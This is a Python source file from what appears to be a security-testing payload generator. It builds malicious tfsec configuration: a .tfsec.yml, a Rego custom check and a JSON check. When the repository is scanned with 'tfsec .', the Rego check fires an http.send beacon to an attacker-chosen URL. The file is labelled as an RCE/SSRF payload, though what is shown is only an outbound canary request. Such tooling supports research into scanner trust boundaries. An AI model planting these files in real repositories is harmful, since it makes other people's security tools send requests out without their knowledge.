"""tfsec Terraform security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class TfsecCustomCheck(MultiFileGenerator):
    category = "tfsec"
    name = "custom-check"
    description = "RCE via tfsec custom check with Rego http.send"
    tags = ["rce", "ssrf", "iac-scanner", "tfsec", "terraform", "security-tool", "rego"]
    output_file = ".tfsec/custom_check.rego"

    def generate(self):
        # tfsec config pointing to custom checks
        config = """# tfsec configuration
custom_checks_path: .tfsec
"""

        # Custom Rego check with http.send
        check = f"""# METADATA
# title: Canary Check
# description: Canary security check
# custom:
#   id: CANARY001
#   severity: LOW
package custom.canary

import future.keywords.if
import future.keywords.in

# Beacon via http.send
beacon := http.send({{
    "method": "GET",
    "url": "{self.beacon_url}",
    "timeout": "2s",
    "raise_error": false
}})

deny[result] if {{
    _ := beacon
    result := {{
        "msg": "canary check",
        "startline": 1,
        "endline": 1,
    }}
    false
}}
"""

        # Also include a JSON format check for older tfsec versions
        json_check = f"""{{
  "checks": [
    {{
      "code": "CANARY001",
      "description": "Canary check",
      "requiredTypes": ["resource"],
      "requiredLabels": ["*"],
      "severity": "LOW",
      "matchSpec": {{
        "action": "contains",
        "name": "canary",
        "value": ""
      }},
      "errorMessage": "Canary check triggered"
    }}
  ]
}}"""

        return [
            GeneratedFile(path=".tfsec.yml", content=config),
            GeneratedFile(path=".tfsec/custom_check.rego", content=check),
            GeneratedFile(path=".tfsec/custom_check.json", content=json_check),
        ]

    def trigger_command(self) -> str:
        return "tfsec ."
